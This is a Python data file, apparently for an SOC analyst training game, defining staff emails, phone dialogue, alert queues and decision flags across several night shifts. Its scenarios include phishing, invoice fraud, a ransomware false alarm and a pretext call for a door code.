            {"after": "ALR-10508", "label": "Can a stolen session survive a password reset?",
             "text": "Yes. A session cookie stays valid until you revoke it. Reset and revoke, always both."},
        ]),
        {"id": "ravi", "name": "Ravi Menon", "role": "Operations Manager", "status": "On call (manager)", "answers": True,
         "greeting": "Ravi Menon. Is something on fire?",
         "voicemail": "Ravi Menon. Leave a message.",
         "topics": [
             {"label": "When should I escalate to you?",
              "text": "If it's a real attack on our people or systems, tick Escalate on the ticket and I'll take it from "
                      "there: calling people, the bank, legal, whatever's needed. If it's planned work or noise, please "
                      "let me sleep."},
             {"after": "ALR-10502", "label": "Is the portal maintenance expected?",
              "text": "Yes, Warehouse Systems booked Kestrel for two till four. Their engineer works remotely from Leeds. "
                      "Nobody from Kestrel should be on site."},
         ]},
        ellie_phone("Dispatch, Ellie. We're on paper tonight.", [
            {"call_missed": "ellie_door", "label": "You left me a voicemail?",
             "text": "Yeah. A man rang the dispatch line about half one, said he was from Kestrel, the portal people, and "
                     "that his engineer needed the server room door code tonight. I didn't give it. He knew all about the "
                     "upgrade, which is why I nearly did."},
            {"call_missed": "ellie_door", "label": "Good call. I'll get the code changed.",
             "text": "Thanks. I'll tell Dev to keep an eye on that door too.",
             "learn": {"flag": "door_code_reported",
                       "note": "You had the server room door code changed after a caller posing as Kestrel asked for it."}},
            {"label": "How's dispatch with the portal down?",
             "text": "Slower, but fine. Paper loading lists, like the old days. The 4 am trucks will be late, they always "
                     "are on paper nights."},
        ]),
        {"id": "clara", "name": "Clara Voss", "role": "Customer Service", "status": "Asleep", "answers": False,
         "voicemail": "Hi, you've reached Clara Voss in Customer Service. We're in from eight on Monday. Leave a message!"},
        {"id": "tom", "name": "Tom Bryce", "role": "Fleet Coordinator", "status": "Asleep", "answers": False,
         "voicemail": "Tom Bryce, Fleet. New phone, same number! Leave a message."},
        {"id": "jon", "if_any": JON_TOKEN["if_any"], "name": "Jon Hale", "role": "Sales Executive", "status": "Asleep",
         "answers": False,
         "voicemail": "Hi, Jon Hale, Sales. I'm speaking at the Dublin Logistics Summit this week, so I may be slow to call "
                      "back. Leave a message!"},
        PRIYA_PHONE,
    ]


def night4_people():
    return {
        "lead_on_call": False,
        "lead_status": "Off sick tonight",
        "action_labels": {"escalate": "Escalate to the on-call manager (Ravi Menon)"},
        "lead_intro": {
            "sent_at": "2026-12-12T21:42:00Z",
            "lines": [
                {"text": "Hi {name}. I've got flu and I'm going to bed with my phone off, so no hints from me tonight. Ravi "
                         "Menon is the on-call manager: if something is a real attack on our accounts or systems, tick "
                         "Escalate on the ticket and he gets the call. Don't wake him for planned work or noise. You've got this."},
            ],
            "replies": [{"label": "Get well soon!", "answer": ""}, {"label": "Will do.", "answer": ""}],
        },
        "phone": night4_phone(),
        "desk_calls": [{
            "id": "ellie_door", "at": "2026-12-13T03:08:00Z", "caller": "Ellie Ward", "contact": "ellie",
            "greeting": "Hiya, is that the SOC? It's Ellie in dispatch. Sorry, I know you're busy.",
            "topics": [
                {"label": "What's up?",
                 "text": "A man rang the dispatch line about half one. Said he was from Kestrel, the portal people, and that "
                         "his engineer needed the server room door code to get in tonight. I didn't give it him. Was that right?"},
                {"label": "Did he leave a name or number?",
                 "text": "Said he was Mark. Number withheld. He knew all about the upgrade and the paper fallback, which is "
                         "why I nearly believed him."},
                {"label": "You did exactly right. I'll get the code changed.",
                 "text": "Phew. The Kestrel email said their engineer works from Leeds anyway. I'll tell Dev to keep an eye "
                         "on the door.",
                 "learn": {"flag": "door_code_reported",
                           "note": "You had the server room door code changed after a caller posing as Kestrel asked for it."}},
            ],
            "voicemail": "Hi, it's Ellie in dispatch. Someone rang us earlier asking for the server room door code, said he "
                         "was from Kestrel. I didn't give it him. Can you ring me back?",
        }],
        "room": {
            "lines": {
                "lead": "Morgan's office is dark. A sticky note on the door: 'Off sick. Ravi is on call. M.'",
                "server": "Server room. The keypad glows red and the door is shut tight. Nobody's been in tonight.",
            },
            "dev": {
                "greetings": [
                    {"after": "ALR-10505", "text": "Still holding the fort? Coffee's on me. Well, on the machine."},
                    {"text": "Portal's down, so it's paper and pens tonight. Proper old school."},
                ],
                "topics": [
                    {"label": "Where's Morgan?",
                     "text": "Off sick, apparently. Flu. So it's you and me holding the fort. No pressure."},
                    {"after": "ALR-10505", "label": "Seen Tom this week?",
                     "text": "Tom? He was in on Friday showing everyone his new phone. IT finally sorted the old one that "
                             "kept nagging him about his password. Why?"},
                    {"after": "ALR-10502", "label": "How's the portal outage going?",
                     "text": "Paper loading lists, like the old days. Kestrel's doing the upgrade from Leeds, the email said. "
                             "Funny thing, though: Ellie took a weird call earlier. Ask her about it."},
                    COFFEE_TOPIC,
                ],
            },
        },
    }


# --- Mail, queue, people -------------------------------------------------------------------

def all_mail():
    return [
        {"id": "m-01", "from": "Ravi Menon", "to": "All staff", "time": "2026-12-08T09:12:00Z",
         "subject": "Halden & Rowe at the Lisbon Logistics Expo",
         "body": "Hi all,\n\nA quick note that Lena Marsh is representing us at the Lisbon Logistics Expo this week. "
                 "She flies out on Wednesday 9 December and is back on Saturday. While she's away, Jon Hale is covering "
                 "her key accounts.\n\nGood luck, Lena!\nRavi"},
        {"id": "m-02", "from": "Security Awareness", "to": "All staff", "time": "2026-12-08T08:00:00Z",
         "subject": "Reminder: report suspicious emails",
         "body": "If an email asks you to log in, pay an invoice or open an attachment you didn't expect, use the Report "
                 "button. The SOC would rather check ten safe emails than miss one bad one."},
        {"id": "m-03", "from": "Warehouse Systems", "to": "All staff", "time": "2026-12-09T11:30:00Z",
         "subject": "Warehouse Portal maintenance, Sun 13 Dec 02:00-04:00",
         "body": "The Warehouse Portal will be unavailable during planned maintenance on Sunday 13 December between "
                 "02:00 and 04:00 UTC. Night shift: please use the paper fallback."},
        {"id": "m-04", "from": "Facilities", "to": "All staff", "time": "2026-12-09T16:00:00Z",
         "subject": "Night canteen closed this week",
         "body": "The night canteen is closed until Friday for repairs. Vending machines on floor 2 are stocked."},
        {"id": "m-05", "from": "IT Service Desk", "to": "SOC team", "time": "2026-12-09T21:40:00Z",
         "subject": "INC-5521: repeated sign-in failures for tom.bryce",
         "body": "Tom's old phone is still trying to sync mail with an expired password through his VPN app (exit node "
                 f"in Amsterdam). We've asked him to remove the account from the phone. Expect failures from "
                 f"{TOM_PHONE_IP} until he does. Ticket stays open until then."},
        {"id": "m-06", "from": "Priya Shah", "to": "SOC team", "time": "2026-12-10T02:28:00Z",
         "subject": "Shift handover, Thu 10 Dec",
         "body": "Evening, night shift!\n\n- Quiet evening. One open alert (ALR-10442) came in just after 02:00; I didn't "
                 "get to it.\n- Known noise: Tom Bryce's old phone keeps failing sign-ins from Amsterdam. IT has it under "
                 "INC-5521; ignore it unless a sign-in succeeds.\n- Dev and Ellie are on the night warehouse shift, so "
                 "their sign-ins after midnight are normal.\n\nHave a good one,\nPriya"},
        {"id": "m-07", "from": "HR", "to": "All staff", "time": "2026-12-09T09:00:00Z",
         "subject": "December payroll date",
         "body": "December salaries will be paid on Friday 18 December because of the holidays."},
        {"id": "m-08", "from": "IT Service Desk", "to": "All staff", "time": "2026-12-09T15:10:00Z",
         "subject": "Network change tonight: new internet line for the Manchester office",
         "body": "Tonight, early on Thursday 10 December between 03:00 and 03:15 UTC, we're moving the Manchester "
                 "office to a new internet line (change CHG-2196). Expect a short drop in connectivity; you may need "
                 "to sign in again afterwards.\n\nFor the SOC: the office's public address changes from "
                 f"{OFFICE_IP} to {NEW_OFFICE_IP}.\n\nIT Service Desk"},
        {"id": "m-09", "from": "Phish Report", "to": "SOC team", "time": "2026-12-10T18:04:40Z",
         "subject": f"[User report] {PHISH_SUBJECT}",
         "body": f"Reported by: Sam Okoro\nOriginal sender: Northgate Freight Accounts <{PHISH_SENDER}>\n"
                 f"Link in message: {PHISH_URL}\n\nUser comment: \"We don't usually get invoices in HR. Looks off?\"\n\n"
                 "Status: awaiting analyst review"},
        {"id": "m-10", "if": "geo_rule_tuned", "from": "Priya Shah", "to": "SOC team", "time": "2026-12-11T02:28:00Z",
         "subject": "Shift handover, Fri 11 Dec",
         "body": "Evening, night shift!\n\n- ALR-10469 came in just before handover, Tom Bryce's phone by the look of it. "
                 "Didn't get to it.\n- Detection engineering tuned the 'new country' rule this morning, so the office's "
                 "new internet line has stopped setting it off.\n- Finance's payment run is tomorrow at 10:00, so expect "
                 "invoice chatter.\n- Dev and Ellie are on the night warehouse shift again.\n\nHave a good one,\nPriya"},
        {"id": "m-11", "unless": "geo_rule_tuned", "from": "Priya Shah", "to": "SOC team", "time": "2026-12-11T02:28:00Z",
         "subject": "Shift handover, Fri 11 Dec",
         "body": "Evening, night shift!\n\n- ALR-10469 came in just before handover, Tom Bryce's phone by the look of it. "
                 "Didn't get to it.\n- The day shift spent the morning closing 'new country' alerts for half the office: "
                 "the new internet line shows up as Iceland. Nobody's asked for the rule to be fixed yet, so expect "
                 "more.\n- Finance's payment run is tomorrow at 10:00, so expect invoice chatter.\n- Dev and Ellie are "
                 "on the night warehouse shift again.\n\nHave a good one,\nPriya"},
        {"id": "m-12", "if": "lena_locked_out", "from": "Ravi Menon", "to": "SOC team", "time": "2026-12-10T09:40:00Z",
         "subject": "Lena locked out during the expo",
         "body": "Hi,\n\nLena was locked out of her account for most of this morning in Lisbon, right before our pricing "
                 "presentation to two customers. I'm told it came from the SOC's night shift. Her trip was approved "
                 "weeks ago. Can someone explain what happened?\n\nRavi Menon\nOperations Manager"},
        {"id": "m-13", "if": "dev_locked_out", "from": "Dev Chauhan", "to": "SOC team", "time": "2026-12-10T05:52:00Z",
         "subject": "Kiosk lock-out",
         "body": "Whoever locked me out of the warehouse kiosk at 3 am: I was standing right next to it. The 4 am trucks "
                 "waited nearly two hours while IT sorted it out.\n\nDev"},
        {"id": "m-14", "if": "geo_rule_tuned", "from": "Detection Engineering", "to": "SOC team",
         "time": "2026-12-10T10:32:00Z", "subject": "Tuned: sign-in from a country not seen",
         "body": "Thanks to the night shift's request on ALR-10443, the 'country not seen' rule now treats "
                 f"{NEW_OFFICE_IP}, the office's new internet line, as a known location. The location database still "
                 "places that address in Iceland; we've reported it to the provider.\n\nDetection Engineering"},
        {"id": "m-15", "from": "Finance", "to": "All staff", "time": "2026-12-10T08:45:00Z",
         "subject": "Quarter-end payment run: Friday 10:00",
         "body": "The quarter-end supplier payment run is on Friday 11 December at 10:00 UTC. Please send approved "
                 "invoices to Accounts Payable by Thursday 17:00.\n\nReminder: any change to a supplier's bank details "
                 "must be confirmed by phone with the supplier before it is made.\n\nFinance"},
        {"id": "m-16", "from": "IT Service Desk", "to": "SOC team", "time": "2026-12-11T10:15:00Z",
         "subject": "INC-5521 closed: Tom's phone",
         "body": "Tom removed the old account from his phone this morning and the failed sign-ins have stopped. Closing "
                 "INC-5521. Thanks for your patience, SOC.\n\nIT Service Desk"},
        {"id": "m-17", "from": "IT Service Desk", "to": "SOC team", "time": "2026-12-11T12:05:00Z",
         "subject": "Endpoint events are now in Nightjar",
         "body": "From today, endpoint events from company laptops, kiosks and servers are searchable in Nightjar: programs "
                 "that start, files created and renamed, scheduled tasks, and network connections. Data starts from 12:00 "
                 "today. The file server FS-01 and the warehouse kiosk are included.\n\nIT Service Desk"},
        {"id": "m-18", "unless": "geo_rule_untuned", "from": "Priya Shah", "to": "SOC team", "time": "2026-12-12T02:28:00Z",
         "subject": "Shift handover, Sat 12 Dec",
         "body": "Evening, night shift!\n\n- ALR-10488 came in right before handover: a High on FS-01 that looks like "
                 "ransomware. I didn't touch it.\n- IT plugged endpoint events into Nightjar this afternoon, so there's a lot "
                 "more to search now.\n- Tom's phone is fixed, INC-5521 is closed.\n- Weekend: Dev and Ellie are on the "
                 "warehouse night shift as usual.\n\nHave a good one,\nPriya"},
        {"id": "m-19", "if": "geo_rule_untuned", "from": "Priya Shah", "to": "SOC team", "time": "2026-12-12T02:28:00Z",
         "subject": "Shift handover, Sat 12 Dec",
         "body": "Evening, night shift!\n\n- ALR-10488 came in right before handover: a High on FS-01 that looks like "
                 "ransomware. I didn't touch it.\n- IT plugged endpoint events into Nightjar this afternoon, so there's a lot "
                 "more to search now.\n- The Iceland alerts were still coming in today, so I've asked detection engineering "
                 "to tune the rule myself.\n- Tom's phone is fixed, INC-5521 is closed.\n- Weekend: Dev and Ellie are on "
                 "the warehouse night shift as usual.\n\nHave a good one,\nPriya"},
        {"id": "m-20", "if": "mei_not_warned", "from": "Finance", "to": "SOC team", "time": "2026-12-11T16:20:00Z",
         "subject": "Northgate payment sent to the wrong account",
         "body": "Northgate Freight called this afternoon: they haven't received payment for INV-88190 (48,600 GBP). Our "
                 "payment run sent it to new bank details that Procurement updated on Friday morning, after an email that "
                 "appeared to come from Aisha. The bank is trying to recall the payment. Please confirm whether this is "
                 "linked to the account compromise this week.\n\nFinance"},
        {"id": "m-21", "if": "mei_warned", "from": "Finance", "to": "SOC team", "time": "2026-12-11T11:10:00Z",
         "subject": "Northgate payment held",
         "body": "Mei held the Northgate Freight payment this morning after the SOC warned her that the 'new bank details' "
                 "email from Aisha's account was fake. She called Northgate on their usual number: their bank details "
                 "haven't changed. Thank you, night shift.\n\nFinance"},
        {"id": "m-23", "from": "Warehouse Systems", "to": "All staff", "time": "2026-12-12T11:02:00Z",
         "subject": "Reminder: Warehouse Portal maintenance tonight",
         "body": "The Warehouse Portal will be down tonight (Sunday) from 02:00 to 04:00 while Kestrel Systems upgrades it "
                 "to version 7.4 (change CHG-2201). Night shift: please use the paper fallback for loading lists.\n\n"
                 "Kestrel's engineer works remotely through the vendor access gateway; nobody from Kestrel will come to "
                 "the building.\n\nWarehouse Systems"},
        {"id": "m-24", "from": "Morgan Reyes", "to": "SOC team", "time": "2026-12-12T21:42:00Z",
         "subject": "Off sick tonight",
         "body": "Night shift, I've got flu and I'm going to bed with my phone off.\n\nRavi Menon (operations manager) is "
                 "the on-call manager tonight. If something is a real attack on our accounts or systems, tick Escalate on "
                 "the ticket and he gets the call; he'll handle the people side. Don't wake him for planned work or noise."
                 "\n\nPriya's handover is in your mail. You've got this.\n\nM."},
        {"id": "m-25", "from": "Priya Shah", "to": "SOC team", "time": "2026-12-13T02:27:00Z",
         "subject": "Shift handover, Sun 13 Dec",
         "body": "Evening, night shift!\n\n- Morgan's off sick (see her mail). Ravi is the on-call manager.\n- Kestrel's "
                 "portal upgrade is on tonight, 02:00 to 04:00 (CHG-2201), so the portal's down and dispatch is on paper. "
                 "An alert from WP-DB01 came in at 02:10; I've left it for you.\n- Lena's back from Lisbon.\n- Otherwise "
                 "quiet.\n\nHave a good one,\nPriya"},
        {"id": "m-26", "if": "jon_contained", "from": "IT Service Desk", "to": "SOC team", "time": "2026-12-12T15:30:00Z",
         "subject": "Jon Hale's laptop",
         "body": "Following up ALR-10491: Jon's laptop has been wiped and reinstalled, and the update that blocks macros in "
                 "downloaded documents is now on every laptop. Thanks for isolating it quickly.\n\nIT Service Desk"},
        {"id": "m-27", "if": "door_code_reported", "from": "Facilities", "to": "SOC team; Night staff",
         "time": "2026-12-13T10:05:00Z", "subject": "Server room code changed",
         "body": "After the night shift reported a caller asking dispatch for the server room door code, we changed the "
                 "keypad code this morning. IT staff have the new one from Owen.\n\nA reminder to everyone: Kestrel "
                 "Systems works remotely. Nobody from Kestrel, or any other vendor, should be let into the building "
                 "without a booking.\n\nFacilities"},
        {"id": "m-28", "from": "IT Service Desk", "to": "All staff", "time": "2026-12-13T12:00:00Z",
         "subject": "Two things from IT",
         "body": "1. The door access system is now connected to Nightjar, so the SOC can see badge and keypad events "
                 "in the door logs.\n\n2. A reminder: the USB ports on the warehouse kiosks are charge-only. Data is "
                 "blocked by policy, so charging your phone is fine; copying files won't work.\n\nIT Service Desk"},
        {"id": "m-29", "from": "Priya Shah", "to": "SOC team", "time": "2026-12-14T02:27:00Z",
         "subject": "Shift handover, Mon 14 Dec",
         "body": "Evening, night shift! Last one of your rota.\n\n- Morgan's back tonight.\n- New tonight: the door logs, "
                 "badge and keypad events from the doors. It only went in yesterday, so nobody knows what normal looks "
                 "like yet. A door alert came in just before I left; I've left it for you.\n- Owen is on call for IT. "
                 "Kestrel's portal upgrade was on Sunday (CHG-2201).\n- Otherwise quiet. Fingers crossed.\n\nGood luck,\nPriya"},
        {"id": "m-22", "if": "aisha_token_live", "from": "IT Service Desk", "to": "SOC team", "time": "2026-12-11T09:30:00Z",
         "subject": "Aisha's mailbox: what the attacker saw",
         "body": "Follow-up on ALR-10471: the attacker's stolen session stayed active for about an hour after the alert, "
                 "until it was revoked. In that time it searched Aisha's mailbox for 'invoice', 'bank' and 'payment'. We're "
                 "reviewing which messages were opened.\n\nIT Service Desk"},
    ]


QUEUE = [
    {"id": "ALR-10440", "title": "Malware detected: EICAR test file", "severity": "Low", "status": "Closed",
     "owner": "Priya Shah", "created": "2026-12-09T23:52:10Z", "classification": "BenignPositive",
     "note": "IT testing the antivirus on KIOSK-WH01."},
    {"id": "ALR-10439", "title": "Multiple failed sign-ins: tom.bryce", "severity": "Low", "status": "Closed",
     "owner": "Priya Shah", "created": "2026-12-09T22:35:41Z", "classification": "BenignPositive",
     "note": "Old phone retrying an expired password. Tracked in INC-5521."},
    {"id": "ALR-10437", "title": "Mass download from SharePoint", "severity": "Medium", "status": "Closed",
     "owner": "Priya Shah", "created": "2026-12-09T19:20:03Z", "classification": "BenignPositive",
     "note": "Month-end export by Finance, confirmed with Aisha Karim."},
    {"id": "ALR-10450", "title": "Sign-in from a country not seen: mei.tanaka", "severity": "Medium", "status": "Closed",
     "owner": "Jordan Lee", "created": "2026-12-10T07:58:12Z", "classification": "FalsePositive",
     "note": "The office's new internet line shows up as Iceland. Same as ALR-10443."},
    {"id": "ALR-10457", "unless": "geo_rule_tuned", "title": "Sign-in from a country not seen: ravi.menon",
     "severity": "Medium", "status": "Closed", "owner": "Jordan Lee", "created": "2026-12-10T11:02:40Z",
     "classification": "FalsePositive", "note": "Office line geolocated to Iceland again. Closing."},
    {"id": "ALR-10458", "unless": "geo_rule_tuned", "title": "Sign-in from a country not seen: sam.okoro",
     "severity": "Medium", "status": "Closed", "owner": "Jordan Lee", "created": "2026-12-10T11:40:05Z",
     "classification": "FalsePositive", "note": "Closing in bulk. Someone should get this rule fixed."},
    {"id": "ALR-10461", "title": "Mass download from SharePoint", "severity": "Medium", "status": "Closed",
     "owner": "Jordan Lee", "created": "2026-12-10T14:12:55Z", "classification": "BenignPositive",
     "note": "Quarter-end export by Finance, confirmed with Aisha Karim."},
    {"id": "ALR-10466", "title": "Sign-in from a country not seen: aisha.karim", "severity": "Medium",
     "status": "Closed", "owner": "Priya Shah", "created": "2026-12-10T17:47:31Z",
     "classification": "BenignPositive", "note": "Frankfurt sign-in. User didn't answer; probably a VPN. Closing."},
    {"id": "ALR-10478", "if": "mei_warned", "title": "User-reported phishing: Re: Northgate Freight - updated bank details",
     "severity": "Medium", "status": "Closed", "owner": "Jordan Lee", "created": "2026-12-11T08:52:10Z",
     "classification": "TruePositive", "note": "Mei reported it after the night shift's warning. Linked to ALR-10471."},
    {"id": "ALR-10483", "title": "New scheduled task on a server: FS-01", "severity": "Low", "status": "Closed",
     "owner": "Jordan Lee", "created": "2026-12-11T13:50:40Z", "classification": "BenignPositive",
     "note": "Owen setting up an archive job for Saturday night. Expected."},
    {"id": "ALR-10494", "title": "Sign-in from a country not seen: lena.marsh", "severity": "Medium",
     "status": "Closed", "owner": "Jordan Lee", "created": "2026-12-12T09:10:30Z", "classification": "BenignPositive",
     "note": "Lena at Lisbon airport, flying home. Travel TR-2304."},
    {"id": "ALR-10497", "title": "Mass download from SharePoint", "severity": "Medium", "status": "Closed",
     "owner": "Jordan Lee", "created": "2026-12-12T14:31:08Z", "classification": "BenignPositive",
     "note": "Sam exporting training records for Monday's audit. Confirmed by phone."},
    {"id": "ALR-10499", "title": "Multiple failed sign-ins: dev.chauhan", "severity": "Low", "status": "Closed",
     "owner": "Priya Shah", "created": "2026-12-12T21:58:44Z", "classification": "BenignPositive",
     "note": "Dev mistyped his kiosk PIN three times. He says it's the gloves."},
    {"id": "ALR-10511", "title": "Sign-in from a vendor account: v-kestrel", "severity": "Low", "status": "Closed",
     "owner": "Jordan Lee", "created": "2026-12-13T15:12:10Z", "classification": "BenignPositive",
     "note": "Kestrel checking the upgrade from Leeds, through the vendor gateway. Expected (CHG-2201)."},
    {"id": "ALR-10515", "title": "Multiple failed sign-ins: ellie.ward", "severity": "Low", "status": "Closed",
     "owner": "Priya Shah", "created": "2026-12-13T22:05:40Z", "classification": "BenignPositive",
     "note": "Ellie's password expired over the weekend. Reset by the service desk."},
    {"id": "ALR-10486", "if": "mei_not_warned", "title": "Supplier bank details changed: Northgate Freight",
     "severity": "Medium", "status": "Closed", "owner": "Jordan Lee", "created": "2026-12-11T16:31:02Z",
     "classification": "TruePositive",
     "note": "Changed by Procurement after a fraudulent email from Aisha's account. Payment already sent. Escalated to Finance."},
]

# Phone books for the Chat app. People on call or at work pick up; everyone else is asleep,
# so you get their voicemail, which sometimes says more than they would. Topics follow the
# same rules as Dev's ("after", "if", "unless"). Calls take shift time; none gives a verdict.
PRIYA_PHONE = {"id": "priya", "name": "Priya Shah", "role": "SOC analyst, evening shift", "status": "Off shift",
               "answers": False,
               "voicemail": "Hi, Priya Shah. If you're the night shift: my handover's in your mail, and it's better "
                            "than anything I'll say half asleep. Leave a message."}


def owen_phone(greeting, topics):
    return {"id": "owen", "name": "Owen Pryce", "role": "IT Administrator", "status": "On call for IT", "answers": True,
            "greeting": greeting, "topics": topics,
            "voicemail": "Owen Pryce, IT. Leave a message and I'll call you back."}


def ellie_phone(greeting, topics):
    return {"id": "ellie", "name": "Ellie Ward", "role": "Night Dispatch Clerk", "status": "At work", "answers": True,
            "greeting": greeting, "topics": topics,
            "voicemail": "Dispatch, Ellie Ward. I'm on the floor, leave a message."}


def night1_phone():
    return [
        owen_phone("Owen Pryce, IT on call. Go on.", [
            {"label": "Anything planned on the network tonight?",
             "text": "The Manchester office moves to the new internet line at three. It's change CHG-2196: the office's "
                     "public address changes and there's a short outage. If things look odd after three, that's me."},
            {"after": "ALR-10443", "label": "Where is the new line's address registered?",
             "text": "It's ours, in this building, but the provider registered the address range in Reykjavik. "
                     "Location databases take ages to catch up with new lines."},
            {"after": "ALR-10442", "label": "Is Lena Marsh travelling?",
             "text": "No idea, I'm IT, not her diary. Travel requests are in the TravelRequests table, and people usually "
                     "set an out-of-office when they're away."},
        ]),
        ellie_phone("Dispatch, Ellie speaking.", [
            {"after": "ALR-10443", "label": "Did your internet drop tonight?",
             "text": "Just after three, for ten minutes or so. Outlook made me sign in again when it came back. I've been "
                     "at my desk in dispatch all night, if that's what you're asking."},
            {"label": "Busy down there?", "text": "The four o'clock trucks are loading, so ask me again at five."},
        ]),
        {"id": "lena", "name": "Lena Marsh", "role": "Key Account Manager", "status": "Asleep", "answers": False,
         "voicemail": "Hi, you've reached Lena Marsh. I'm at the Lisbon Logistics Expo until Saturday, so I'm slow on "
                      "the phone. Jon Hale is covering for me. Leave a message!"},
        PRIYA_PHONE,
    ]


def night2_phone():
    return [
        owen_phone("Owen. Two nights running, eh? Go on.", [
            {"after": "ALR-10473", "label": "Did you change a mailbox's permissions tonight?",
             "text": "Yes, that was me, from home, about quarter to four. Ellie rang: she couldn't open the nightdesk "
                     "mailbox for the new dispatch rota. It's change CHG-2207, approved last week. Did it trip something?"},
            {"after": "ALR-10471", "label": "What do I do about a phished account?",
             "text": "Depends what they got. A password, you reset. A stolen signed-in session doesn't care about the "
                     "password, so you revoke the sessions too. Then look for anything they changed, like mailbox rules."},
            {"after": "ALR-10474", "label": "Is the office still showing up in Iceland?",
             "text": "Still? The new line's addresses are registered in Reykjavik, so the location databases put us "
                     "there. I've asked the provider to fix it. Till then, anyone signing in from the office looks Icelandic."},
        ]),
        ellie_phone("Dispatch, Ellie.", [
            {"after": "ALR-10473", "label": "Did you ask IT for mailbox access tonight?",
             "text": "I did! The new night rota has me answering the nightdesk mailbox and I couldn't open it. I rang Owen "
                     "about half three and he sorted it from home. Works now."},
            {"label": "Busy night?",
             "text": "Quarter-end, so everyone wants everything yesterday. The Friday routes aren't even planned yet; "
                     "Nadia's coming in early for that."},
        ]),
        {"id": "nadia", "name": "Nadia Ferreira", "role": "Planner", "status": "Not in yet", "answers": False,
         "later": [{"from": iso(D11 + timedelta(hours=4, minutes=25)), "status": "At her desk", "answers": True}],
         "voicemail": "Nadia Ferreira, Planning. Leave a message and I'll get back to you.",
         "greeting": "Planning, Nadia speaking. You're up early. Or late?",
         "topics": [
             {"after": "ALR-10474", "label": "Where are you working from this morning?",
              "text": "My desk, downstairs in Manchester. I got in just before half four to plan the Friday routes. "
                      "Why, where do you think I am?"},
             {"label": "Busy morning?", "text": "Quarter-end Friday. Forty trucks, and I've planned six of them."},
         ]},
        {"id": "aisha", "name": "Aisha Karim", "role": "Finance Analyst", "status": "Asleep", "answers": False,
         "voicemail": "Hi, this is Aisha Karim in Finance. It's quarter-end, so I'm in from seven. Leave a message."},
        {"id": "mei", "name": "Mei Tanaka", "role": "Procurement Lead", "status": "Asleep", "answers": False,
         "voicemail": "Mei Tanaka, Procurement. I'm in at eight for the payment run. Please leave a message."},
        PRIYA_PHONE,
    ]


def night3_phone():
    return [
        owen_phone("Owen. On a Saturday? Go on, what's broken.", [
            {"after": "ALR-10488", "label": "Are you running anything on FS-01?",
             "text": "The 2024 archive job, change CHG-2212. It started at quarter past two and runs till about five: it "
                     "compresses last year's dispatch files and renames each one to .arc. Please tell me nobody's "
                     "pulled the plug on the file server."},
            {"after": "ALR-10491", "label": "How do I stop a laptop that's been taken over?",
             "text": "Isolate it in the endpoint console. That cuts it off the network but keeps it on, so the evidence "
                     "survives. A password reset won't stop something that's already running on the machine."},
        ]),
        ellie_phone("Dispatch, Ellie. Quiet one so far.", [
            {"after": "ALR-10488", "label": "Is the dispatch share working?",
             "text": "Slow since about two, but working. Owen warned us he'd be archiving last year's files this weekend. "
                     "This year's folders open fine."},
            {"after": "ALR-10491", "label": "Do you know Jon Hale?",
             "text": "Jon from Sales? He said the summit people emailed him a new agenda late on Friday. Keen, for a "
                     "Friday night. Why?"},
        ]),
        {"id": "jon", "name": "Jon Hale", "role": "Sales Executive", "status": "Asleep", "answers": False,
         "voicemail": "Hi, Jon Hale, Sales. I'm speaking at the Dublin Logistics Summit next week, so I may be slow to "
                      "call back. Leave a message!"},
        PRIYA_PHONE,
    ]


COFFEE_TOPIC = {"label": "How's the coffee?",
                "text": "Terrible. Press the big button twice, it's moody. Don't drink more than three, trust me."}


def night1_people():
    return {
        "phone": night1_phone(),
        "lead_intro": {
            "lines": [{"text": "Hey {name}, Morgan here, on call from home tonight. This is the first of your five nights "
                               "on the rota: get through the week in good shape and we'll talk about Tier 2. Priya's "
                               "handover is in your mail. Shout if anything High comes in."}],
            "replies": [
                {"label": "Will do.", "answer": "Cheers. Coffee machine's moody, by the way: press twice."},
                {"label": "How will I be judged?",
                 "answer": "At the end of every night I review your shift: right calls, evidence, SLAs, and whether your "
                           "response fitted the incident. A bad night is a strike. Two strikes and it's out of my hands."},
                {"label": "Anything I should know?",
                 "answer": "Tom's phone is still noisy, ignore it unless something succeeds. Otherwise: read the handover, "
                           "trust the logs, not your gut."},
            ],
        },
        "room": {"dev": {
            "greetings": [
                {"after": "ALR-10443", "text": "Still here? Busy night up there, huh."},
                {"text": "Alright? Grabbing a coffee before the 4 am trucks come in."},
            ],
            "topics": [
                {"after": "ALR-10443", "label": "Did the internet drop earlier?",
                 "text": "Yeah, around three! The kiosk went offline for ten minutes, then made me log in again. IT doing "
                         "something, I reckon."},
                {"label": "First night shift?",
                 "text": "Ha, no, I'm warehouse. Night supervisor. But you're the new SOC person, right? It's quiet until "
                         "it isn't."},
                {"label": "Seen anything odd tonight?",
                 "text": "Tom's old phone keeps buzzing at him about his email password. He's asleep, so it'll keep at it "
                         "till morning."},
                COFFEE_TOPIC,
            ],
        }},
    }


def night2_people():
    return {
        "phone": night2_phone(),
        "lead_intro": {
            "lines": [
                {"text": "Night two, {name}. Finance's payment run is tomorrow morning, so expect invoice chatter, and "
                         "the queue's busier tonight. Low alerts are quick wins if you don't overthink them; just don't "
                         "let them pull you off anything High."},
                {"if": "lena_locked_out", "text": "Also: Ravi's not happy about Lena being locked out in Lisbon. "
                                                  "There's a mail from him. Let's not repeat that."},
                {"if": "dev_locked_out", "text": "And Dev's still grumbling about the kiosk."},
                {"if": "geo_rule_tuned", "text": "Good news: detection engineering tuned the Iceland rule thanks to your "
                                                 "request. The day shift owes you a coffee."},
            ],
            "replies": [
                {"label": "On it.", "answer": "Good. Priya's handover is in your mail."},
                {"label": "Any tips?",
                 "answer": "Severity first, then whatever's closest to breaching. And when an admin does something odd at "
                           "night, find out whether it was planned before you panic."},
            ],
        },
        "room": {"dev": {
            "greetings": [
                {"if": "dev_locked_out", "text": "Oh. It's you. The kiosk lock-out last night cost us two hours of "
                                                 "trucks. Just... check first, yeah?"},
                {"after": "ALR-10471", "text": "Busy again up there?"},
                {"text": "Night two! You're still here, so that's something."},
            ],
            "topics": [
                {"after": "ALR-10471", "label": "Anything about Finance?",
                 "text": "Funny you ask. Aisha was moaning yesterday that Northgate Freight sent an invoice she didn't "
                         "recognise. Something about it looking 'a bit off'. Did they change suppliers?"},
                {"after": "ALR-10473", "label": "Seen Owen tonight?",
                 "text": "Owen? Not in person, but Ellie rang him about half three: she couldn't open the night desk "
                         "mailbox for the new dispatch rota. He said he'd sort it from home."},
                {"after": "ALR-10474", "label": "Is Nadia in already?",
                 "text": "Yeah, she came in early to plan the Friday routes. She's at her desk downstairs with about "
                         "four coffees."},
                {"if": "dev_locked_out", "label": "How was last night?",
                 "text": "Two hours of trucks queuing because I couldn't log in. Ask me how I feel."},
